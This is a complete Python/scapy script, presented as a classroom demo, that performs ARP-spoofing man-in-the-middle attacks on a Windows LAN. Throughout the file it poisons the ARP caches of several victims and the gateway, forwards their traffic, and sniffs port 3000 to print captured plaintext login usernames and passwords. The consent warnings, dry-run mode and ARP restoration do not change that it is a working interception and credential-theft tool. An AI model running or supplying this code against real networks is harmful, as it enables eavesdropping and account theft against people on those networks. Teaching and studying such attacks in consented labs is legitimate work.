#!/usr/bin/env python3
"""
Classroom ARP-spoofing MITM demo (Windows).

Use ONLY on a private network you own or have explicit written permission
to test, against machines that have consented to the demo. Do not run this
against networks or devices you do not control.

Requirements:
  - Run as Administrator (ARP injection, packet capture, and netsh both need it)
  - Npcap installed with "WinPcap API-compatible Mode" checked
  - pip install scapy

Interface selection:
  By default the script auto-picks a physical WiFi/wireless adapter whose
  IPv4 address is on the same /24 as the gateway IP, explicitly skipping
  virtual adapters (VirtualBox/VMware, VPN, Bluetooth, loopback, generic
  "miniport" entries). Use --iface to force a specific adapter by its
  friendly name (e.g. "Wi-Fi") or its driver description (e.g.
  "Intel(R) Wi-Fi 6 AX201 160MHz") if auto-detection ever picks wrong.
  The selected interface's name, description, and IP are always printed
  before any ARP traffic is sent.

Usage:
  python sniff.py --victims-file victims.txt <gateway_lan_ip> [--iface "Wi-Fi"]
  python sniff.py --victims-file victims.txt <gateway_lan_ip> --dry-run   # preview only, sends nothing

Victims file format:
  Plain text, one IP address per line. Blank lines and lines starting with
  '#' are treated as comments and ignored. See victims.txt for an example.

What it does:
  1. Selects a network interface (auto-detected or via --iface) and passes
     it explicitly to every ARP/sniff call, so MAC resolution, spoofing,
     and sniffing all happen on the same real adapter instead of scapy's
     own routing-table guess.
  2. Reads the victims file and resolves the MAC address of every listed
     victim IP (plus the gateway's). Any victim that fails to resolve
     (device offline) is skipped with a warning instead of blocking the
     rest, and a summary table of every listed IP's resolution status is
     printed before any spoofing starts.
  3. Enables IP forwarding on that interface so victims' traffic keeps
     flowing to the internet while it's being routed through us.
  4. Starts one spoofing thread per successfully-resolved victim, all
     running concurrently from this single process. Each thread
     continuously sends spoofed ARP replies to its victim ("the gateway is
     at my MAC") and to the gateway ("this victim is at my MAC"), so
     traffic between them passes through this machine.
  5. Sniffs traffic to/from any resolved victim on TCP port 3000 and tries
     to parse it as an HTTP POST login. Live output is deliberately kept
     to two line types per victim so a class demo isn't drowned in noise:
     a "CAPTURED PLAINTEXT LOGIN username=... password=..." line, and the
     single HTTP response line that comes back immediately after that
     capture on the same connection. All other traffic (GET requests,
     other POSTs, 404s, non-HTTP/encrypted bytes) is parsed but not
     printed. Every printed line is prefixed with the victim IP it came
     from, so multiple victims' traffic stays distinguishable in one
     scrolling output.
  6. On Ctrl+C, attempts to restore the real ARP mappings for EVERY
     successfully-spoofed victim (logging each restoration's success or
     failure individually) and disables IP forwarding again, so victims'
     connections are left working.
"""

import argparse
import ctypes
import ipaddress
import re
import subprocess
import sys
import threading
import time
from datetime import datetime
from functools import partial
from urllib.parse import parse_qs

from scapy.all import ARP, IP, TCP, Ether, Raw, get_if_hwaddr, sendp, sniff, srp1
from scapy.arch.windows import get_windows_if_list

# Live-watched during class demos rather than piped through a wrapper, so make
# every print appear immediately instead of sitting in a buffer (like `python -u`).
try:
    sys.stdout.reconfigure(line_buffering=True)
except (AttributeError, ValueError):
    pass

PORT = 3000
SPOOF_INTERVAL = 2  # seconds between re-sent spoofed ARP replies

HTTP_REQUEST_RE = re.compile(r"^(GET|POST|PUT|DELETE|HEAD|OPTIONS|PATCH) \S+ HTTP/\d\.\d")
HTTP_RESPONSE_RE = re.compile(r"^HTTP/\d\.\d \d{3}")

# Adapter descriptions/names containing these are never auto-selected.
EXCLUDE_KEYWORDS = ("virtualbox", "virtual adapter", "loopback", "vpn", "bluetooth", "miniport")
# Preferred: looks like an actual WiFi/wireless adapter.
PREFER_KEYWORDS = ("wi-fi", "wifi", "wireless", "802.11")
# Fallback: common WiFi chipset vendors, only used if no PREFER_KEYWORDS match.
FALLBACK_VENDOR_KEYWORDS = ("intel", "realtek", "broadcom", "qualcomm", "atheros")
# Windows exposes internal protocol-stack layers (WFP filters, NDIS lightweight
# filters, QoS Scheduler, Npcap's own packet driver, virtual WiFi filter driver)
# as separate pseudo-interfaces that repeat the physical adapter's description
# as a substring. These are never a real capturable adapter.
SUBLAYER_KEYWORDS = (
    "wfp", "ndis", "filter", "qos", "npcap", "virtual wifi",
    "native wifi", "scheduler", "miniport", "light-weight",
)
# Unicode bidi/RTL control marks (e.g. U+200F around Arabic-localized adapter
# names) that are invisible in a terminal but break exact string comparison.
_BIDI_CODEPOINTS = (0x200E, 0x200F, 0x202A, 0x202B, 0x202C, 0x202D, 0x202E, 0x2066, 0x2067, 0x2068, 0x2069)
BIDI_CONTROL_RE = re.compile("[" + "".join(chr(cp) for cp in _BIDI_CODEPOINTS) + "]")


def clean_text(s):
    return BIDI_CONTROL_RE.sub("", s or "")


stop_event = threading.Event()


def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False


def iface_label(candidate):
    name = clean_text(candidate.get("name"))
    desc = clean_text(candidate.get("description"))
    return f"name={name!r} description={desc!r}"


def iface_line(candidate):
    ips = ", ".join(str(a) for a in iface_ipv4s(candidate)) or "no IPv4"
    return f"{iface_label(candidate)} ips=[{ips}]"


def iface_ipv4s(candidate):
    raw = candidate.get("ips") or candidate.get("ip") or []
    if isinstance(raw, str):
        raw = [raw]
    result = []
    for ip in raw:
        try:
            result.append(ipaddress.IPv4Address(ip))
        except ValueError:
            continue
    return result


def in_same_24(addr, target_ip):
    network = ipaddress.ip_network(f"{target_ip}/24", strict=False)
    return addr in network


def print_all_interfaces():
    for c in get_windows_if_list():
        print(f"    {iface_line(c)}")


def find_iface_by_hint(hint):
    """Resolve --iface. Exact match (bidi-stripped, case-insensitive) wins outright;
    only falls back to substring matching (excluding internal sub-layer pseudo-adapters)
    if no exact match exists."""
    hint_clean = clean_text(hint).strip().lower()
    candidates = get_windows_if_list()

    exact = [
        c
        for c in candidates
        if clean_text(c.get("name")).strip().lower() == hint_clean
        or clean_text(c.get("description")).strip().lower() == hint_clean
    ]
    if exact:
        return exact

    substring_matches = []
    for c in candidates:
        text = f"{clean_text(c.get('name'))} {clean_text(c.get('description'))}".lower()
        if any(bad in text for bad in SUBLAYER_KEYWORDS):
            continue
        if hint_clean in text:
            substring_matches.append(c)
    return substring_matches


def auto_select_iface(target_ip):
    ranked = []
    for c in get_windows_if_list():
        text = f"{c.get('name', '')} {c.get('description', '')}".lower()
        if any(bad in text for bad in EXCLUDE_KEYWORDS):
            continue
        if any(good in text for good in PREFER_KEYWORDS):
            rank = 0
        elif any(vendor in text for vendor in FALLBACK_VENDOR_KEYWORDS):
            rank = 1
        else:
            rank = 2
        ranked.append((rank, c))
    ranked.sort(key=lambda pair: pair[0])

    for _, c in ranked:
        if any(in_same_24(addr, target_ip) for addr in iface_ipv4s(c)):
            return c
    return None


def read_victims_file(path):
    """Parse a victims file: one IP per line, blank lines and '#' comments ignored.
    Returns an ordered, de-duplicated list of syntactically valid IPv4 strings."""
    try:
        with open(path, "r", encoding="utf-8") as f:
            lines = f.readlines()
    except OSError as e:
        print(f"ERROR: could not read victims file '{path}': {e}")
        sys.exit(1)

    seen = set()
    ips = []
    for lineno, raw_line in enumerate(lines, start=1):
        line = raw_line.strip()
        if not line or line.startswith("#"):
            continue
        try:
            ipaddress.IPv4Address(line)
        except ValueError:
            print(f"WARNING: skipping invalid IP on line {lineno} of '{path}': {line!r}")
            continue
        if line in seen:
            print(f"WARNING: duplicate victim IP on line {lineno} of '{path}': {line!r} (already listed)")
            continue
        seen.add(line)
        ips.append(line)
    return ips


def get_mac(ip, iface, retries=5, timeout=1):
    """Resolve ip's MAC via an explicit ARP request on iface (no routing-table guessing)."""
    request = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=1, pdst=ip)
    for _ in range(retries):
        reply = srp1(request, iface=iface, timeout=timeout, verbose=False)
        if reply is not None and reply.haslayer(ARP):
            return reply[ARP].hwsrc
    return None


def set_ip_forwarding(iface_name, enabled):
    state = "enabled" if enabled else "disabled"
    try:
        subprocess.run(
            ["netsh", "interface", "ipv4", "set", "interface", iface_name, f"forwarding={state}"],
            check=True,
            capture_output=True,
        )
        return True
    except (subprocess.CalledProcessError, OSError) as e:
        detail = e.stderr.decode(errors="ignore").strip() if getattr(e, "stderr", None) else str(e)
        print(f"WARNING: could not set forwarding={state} on '{iface_name}': {detail}")
        return False


def spoof(target_ip, target_mac, impersonate_ip, attacker_mac, iface):
    pkt = Ether(dst=target_mac, src=attacker_mac) / ARP(
        op=2, pdst=target_ip, hwdst=target_mac, psrc=impersonate_ip, hwsrc=attacker_mac
    )
    sendp(pkt, iface=iface, verbose=False)


def restore(target_ip, target_mac, real_ip, real_mac, attacker_mac, iface):
    pkt = Ether(dst=target_mac, src=attacker_mac) / ARP(
        op=2, pdst=target_ip, hwdst=target_mac, psrc=real_ip, hwsrc=real_mac
    )
    sendp(pkt, iface=iface, count=5, verbose=False)


def spoof_loop(victim_ip, victim_mac, gateway_ip, gateway_mac, attacker_mac, iface):
    while not stop_event.is_set():
        spoof(victim_ip, victim_mac, gateway_ip, attacker_mac, iface)   # tell victim: "I am the gateway"
        spoof(gateway_ip, gateway_mac, victim_ip, attacker_mac, iface)  # tell gateway: "I am this victim"
        stop_event.wait(SPOOF_INTERVAL)


def try_parse_http(raw_bytes):
    """Return decoded text if raw_bytes looks like a real HTTP message, else None."""
    try:
        text = raw_bytes.decode("utf-8")
    except UnicodeDecodeError:
        return None
    first_line = text.split("\r\n", 1)[0]
    if HTTP_REQUEST_RE.match(first_line) or HTTP_RESPONSE_RE.match(first_line):
        return text
    return None


# victim_ip -> set of (username, password) pairs already printed for that victim.
# Scoped per victim so retransmitted packets don't spam duplicate capture lines,
# without two different victims submitting the same dummy creds masking each other.
_seen_credentials = {}

# (victim_ip, frozenset({sport, dport})) keys identifying TCP connections that just
# had a login POST captured on them, so we print exactly the one response that
# comes back on that same connection and stay silent on every other GET/POST/404.
_awaiting_response = set()


def handle_packet(pkt, victim_ips):
    if not (pkt.haslayer(TCP) and pkt.haslayer(Raw)):
        return

    if pkt.haslayer(IP):
        src, dst = pkt[IP].src, pkt[IP].dst
        victim_ip = src if src in victim_ips else (dst if dst in victim_ips else f"{src}->{dst}")
    else:
        victim_ip = "unknown"

    raw = bytes(pkt[Raw].load)
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    http_text = try_parse_http(raw)
    if http_text is None:
        return  # non-HTTP/encrypted data: silent during live capture

    conn_key = (victim_ip, frozenset((pkt[TCP].sport, pkt[TCP].dport)))
    first_line = http_text.split("\r\n", 1)[0]

    if http_text.startswith("POST") and "\r\n\r\n" in http_text:
        body = http_text.split("\r\n\r\n", 1)[1]
        fields = parse_qs(body)
        username = fields.get("username", [None])[0]
        password = fields.get("password", [None])[0]
        if username or password:
            cred_key = (username, password)
            seen = _seen_credentials.setdefault(victim_ip, set())
            if cred_key not in seen:
                seen.add(cred_key)
                print(f"[{victim_ip}] [{ts}] CAPTURED PLAINTEXT LOGIN username={username} password={password}")
                _awaiting_response.add(conn_key)
        return

    if HTTP_RESPONSE_RE.match(first_line) and conn_key in _awaiting_response:
        _awaiting_response.discard(conn_key)
        print(f"[{victim_ip}] [{ts}] plaintext HTTP: {first_line}")


def build_bpf_filter(victim_ips):
    clause = " or ".join(f"host {ip}" for ip in victim_ips)
    return f"tcp port {PORT} and ({clause})"


def cleanup(victims, gateway_ip, gateway_mac, attacker_mac, iface_name, scapy_iface, spoof_threads=None):
    print("\n[*] Stopping ARP spoofing and restoring real ARP mappings...")
    stop_event.set()
    for t in spoof_threads or []:
        t.join(timeout=SPOOF_INTERVAL + 2)

    for victim_ip, victim_mac in victims.items():
        try:
            restore(victim_ip, victim_mac, gateway_ip, gateway_mac, attacker_mac, scapy_iface)
            restore(gateway_ip, gateway_mac, victim_ip, victim_mac, attacker_mac, scapy_iface)
            print(f"[*] Restored ARP mapping for {victim_ip}: OK")
        except Exception as e:
            print(f"WARNING: failed to restore ARP mapping for {victim_ip}: {e}")
    if victims:
        time.sleep(1)

    print("[*] Disabling IP forwarding...")
    try:
        set_ip_forwarding(iface_name, False)
    except Exception as e:
        print(f"WARNING: failed to disable IP forwarding: {e}")

    print("[*] Cleanup complete. Victims' connections should be back to normal.")
    print("    (If any still look wrong, have that device run 'arp -d *'.)")


def dry_run(selected, victim_ips, gateway_ip):
    attacker_mac = "AA:AA:AA:AA:AA:AA"
    gateway_mac = "CC:CC:CC:CC:CC:CC"
    placeholder_victim_mac = "BB:BB:BB:BB:BB:BB"
    # Display-only: the real run uses selected["name"] unstripped for netsh/scapy,
    # since that's the literal identifier Windows registered.
    iface_name = clean_text(selected.get("name"))

    print("=" * 70)
    print(" DRY RUN — no packets sent, no ARP/forwarding changes made")
    print("=" * 70)
    print("[*] Placeholder MACs shown below; a real run resolves these via ARP.")
    print(f"    Attacker MAC : {attacker_mac}")
    print(f"    Gateway {gateway_ip:15s} -> {gateway_mac}")
    print()
    print(f"[*] Victims file lists {len(victim_ips)} candidate IP(s):")
    for ip in victim_ips:
        print(f"    Victim  {ip:15s} -> {placeholder_victim_mac}")
    print()
    print(f'[dry-run] Would run: netsh interface ipv4 set interface "{iface_name}" forwarding=enabled')
    print()
    print(f"[dry-run] Would send these spoofed ARP replies every {SPOOF_INTERVAL}s per victim until Ctrl+C:")
    for ip in victim_ips:
        print(
            f"    ARP is-at -> dst_ip={ip:15s} dst_mac={placeholder_victim_mac}  "
            f"claims src_ip={gateway_ip:15s} is-at src_mac={attacker_mac}"
            "   (tells VICTIM: gateway is at attacker's MAC)"
        )
        print(
            f"    ARP is-at -> dst_ip={gateway_ip:15s} dst_mac={gateway_mac}  "
            f"claims src_ip={ip:15s} is-at src_mac={attacker_mac}"
            "   (tells GATEWAY: this victim is at attacker's MAC)"
        )
    print()
    print(f"[dry-run] Would sniff with BPF filter: {build_bpf_filter(victim_ips) if victim_ips else '(no victims)'}")
    print()
    print("[dry-run] On Ctrl+C, would send these restoring ARP replies per victim:")
    for ip in victim_ips:
        print(
            f"    ARP is-at -> dst_ip={ip:15s} dst_mac={placeholder_victim_mac}  "
            f"restores src_ip={gateway_ip:15s} is-at src_mac={gateway_mac}"
        )
        print(
            f"    ARP is-at -> dst_ip={gateway_ip:15s} dst_mac={gateway_mac}  "
            f"restores src_ip={ip:15s} is-at src_mac={placeholder_victim_mac}"
        )
    print()
    print(f'[dry-run] Would run: netsh interface ipv4 set interface "{iface_name}" forwarding=disabled')
    print()
    print("[dry-run] No admin privileges, ARP traffic, or netsh changes were used for this preview.")


def main():
    parser = argparse.ArgumentParser(
        description="Classroom ARP-spoofing MITM demo. Authorized/consented private networks only."
    )
    parser.add_argument(
        "--victims-file",
        required=True,
        help="Path to a text file listing victim LAN IPs, one per line "
        "(blank lines and lines starting with '#' are ignored as comments)",
    )
    parser.add_argument("gateway_ip", help="LAN IP address of the router/gateway")
    parser.add_argument(
        "--iface",
        help='Force a specific adapter: match by friendly name (e.g. "Wi-Fi") or driver '
        'description (e.g. "Intel(R) Wi-Fi 6 AX201 160MHz"). Overrides auto-detection.',
    )
    parser.add_argument(
        "--dry-run",
        action="store_true",
        help="Print what ARP spoofing and cleanup would do, without sending any packets or changing network settings",
    )
    args = parser.parse_args()

    victim_ips = read_victims_file(args.victims_file)
    if not victim_ips:
        print(f"ERROR: no valid victim IPs found in '{args.victims_file}'.")
        sys.exit(1)

    if args.iface:
        matches = find_iface_by_hint(args.iface)
        if not matches:
            print(f'ERROR: no network interface matches --iface "{args.iface}". Known interfaces:')
            print_all_interfaces()
            sys.exit(1)
        if len(matches) > 1:
            print(f'ERROR: --iface "{args.iface}" matches multiple interfaces, be more specific:')
            for c in matches:
                print(f"    {iface_line(c)}")
            sys.exit(1)
        selected = matches[0]
        addrs = iface_ipv4s(selected)
        if not any(in_same_24(a, args.gateway_ip) for a in addrs):
            shown = ", ".join(str(a) for a in addrs) or "none"
            print(
                f"WARNING: interface ({iface_label(selected)}) has IPv4 address(es) [{shown}], which "
                f"doesn't look like gateway {args.gateway_ip}'s /24 subnet. Continuing anyway since "
                "--iface was explicit, but MAC resolution may fail."
            )
    else:
        selected = auto_select_iface(args.gateway_ip)
        if selected is None:
            print(
                f"ERROR: could not auto-select a physical network interface on the same /24 subnet "
                f"as gateway {args.gateway_ip}. Pick one explicitly with --iface. Known interfaces:"
            )
            print_all_interfaces()
            sys.exit(1)

    iface_ips = [str(a) for a in iface_ipv4s(selected)]
    print("=" * 70)
    print(" CLASSROOM ARP-SPOOFING MITM DEMO")
    print(" Use only on a private network you own, with participants' consent.")
    print("=" * 70)
    print(f"[*] Selected interface : {clean_text(selected.get('name'))}")
    print(f"    Description        : {clean_text(selected.get('description'))}")
    print(f"    IPv4 address(es)   : {', '.join(iface_ips) if iface_ips else '(none found)'}")

    own_ips = set(iface_ipv4s(selected))
    usable_victim_ips = []
    for ip in victim_ips:
        try:
            addr = ipaddress.IPv4Address(ip)
        except ValueError:
            addr = None
        if addr is not None and addr in own_ips:
            print(
                f"WARNING: victim {ip} matches this machine's own IP — ARP spoofing requires a "
                "SEPARATE physical device as the victim, not this machine itself. Skipping."
            )
            continue
        usable_victim_ips.append(ip)

    if not usable_victim_ips:
        print("ERROR: no usable victim IPs remain after filtering out this machine's own IP(s).")
        sys.exit(1)

    if args.dry_run:
        dry_run(selected, usable_victim_ips, args.gateway_ip)
        return

    if not is_admin():
        print("ERROR: this script performs ARP spoofing and packet capture; run it as Administrator.")
        sys.exit(1)

    # Plain friendly-name string: send()/sniff()/srp1() all resolve this themselves,
    # so every network op below uses the exact same interface, no guessing involved.
    scapy_iface = selected.get("name")
    iface_name = scapy_iface

    print("[*] Resolving MAC addresses (gateway and victims must be online)...")

    gateway_mac = get_mac(args.gateway_ip, scapy_iface)
    if not gateway_mac:
        print(f"ERROR: could not resolve MAC address for gateway {args.gateway_ip}.")
        print(f"    (ARP request was sent on interface: {scapy_iface})")
        sys.exit(1)

    resolved = {}
    statuses = {}
    for ip in usable_victim_ips:
        mac = get_mac(ip, scapy_iface)
        if mac:
            resolved[ip] = mac
            statuses[ip] = mac
        else:
            print(f"WARNING: could not resolve MAC for victim {ip} (device appears offline) — skipping.")
            statuses[ip] = "OFFLINE - skipped"

    print("-" * 70)
    print(f"{'VICTIM IP':15s} STATUS")
    print("-" * 70)
    for ip in usable_victim_ips:
        print(f"{ip:15s} {statuses[ip]}")
    print("-" * 70)

    if not resolved:
        print("ERROR: none of the victim IPs resolved to a MAC address; nothing to spoof.")
        sys.exit(1)

    try:
        my_mac = get_if_hwaddr(scapy_iface)
    except Exception:
        my_mac = selected.get("mac", "unknown")

    print(f"[*] Attacker MAC : {my_mac}")
    print(f"[*] Gateway {args.gateway_ip:15s} -> {gateway_mac}")

    spoof_threads = []
    try:
        print("[*] Enabling IP forwarding so victims' internet keeps working...")
        set_ip_forwarding(iface_name, True)

        for victim_ip, victim_mac in resolved.items():
            t = threading.Thread(
                target=spoof_loop,
                args=(victim_ip, victim_mac, args.gateway_ip, gateway_mac, my_mac, scapy_iface),
                daemon=True,
            )
            spoof_threads.append(t)
            t.start()

        print(f"[*] ARP spoofing started for {len(resolved)} victim(s); their traffic should now route through this machine.")
        print(f"[*] Sniffing traffic to/from [{', '.join(resolved.keys())}] on port {PORT}... (Ctrl+C to stop)\n")

        sniff(
            filter=build_bpf_filter(resolved.keys()),
            prn=partial(handle_packet, victim_ips=set(resolved.keys())),
            store=False,
            iface=scapy_iface,
        )
    except KeyboardInterrupt:
        pass
    finally:
        cleanup(resolved, args.gateway_ip, gateway_mac, my_mac, iface_name, scapy_iface, spoof_threads)


if __name__ == "__main__":
    main()
